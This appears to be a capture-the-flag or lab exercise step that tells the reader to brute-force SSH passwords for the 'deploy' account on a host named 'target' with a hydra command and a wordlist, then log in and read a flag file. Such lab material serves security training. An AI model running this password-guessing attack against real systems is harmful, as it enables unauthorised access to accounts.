You already know the `deploy` account exists on `target`, and SSH accepts passwords. Test common passwords from `/usr/share/wordlists/common.txt` against `deploy@target`:

```
hydra -l deploy -P /usr/share/wordlists/common.txt -t 4 -f ssh://target
```

Once you have a working password, log in with `ssh deploy@target` and read `/home/deploy/flag.txt`.
